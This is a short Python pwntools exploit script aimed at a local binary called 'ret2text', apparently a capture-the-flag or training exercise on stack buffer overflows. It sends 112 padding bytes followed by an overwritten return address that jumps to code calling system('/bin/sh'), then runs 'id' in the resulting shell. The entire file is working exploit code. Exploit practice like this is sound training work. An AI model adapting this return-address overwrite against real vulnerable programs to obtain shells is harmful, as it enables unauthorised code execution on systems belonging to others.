#!/usr/bin/env python3
from pwn import *

context(arch="i386", os="linux", log_level="info")

OFFSET = 112
SYSTEM_CALL = 0x0804863A  # mov dword ptr [esp], "/bin/sh"; call system@plt

p = process("../run/ret2text")
p.recvuntil(b"anything?")
p.sendline(b"A" * OFFSET + p32(SYSTEM_CALL))
p.recvuntil(b"next time !")
p.sendline(b"echo RET2TEXT_OK; id; exit")
print(p.recvall(timeout=3).decode(errors="replace"))
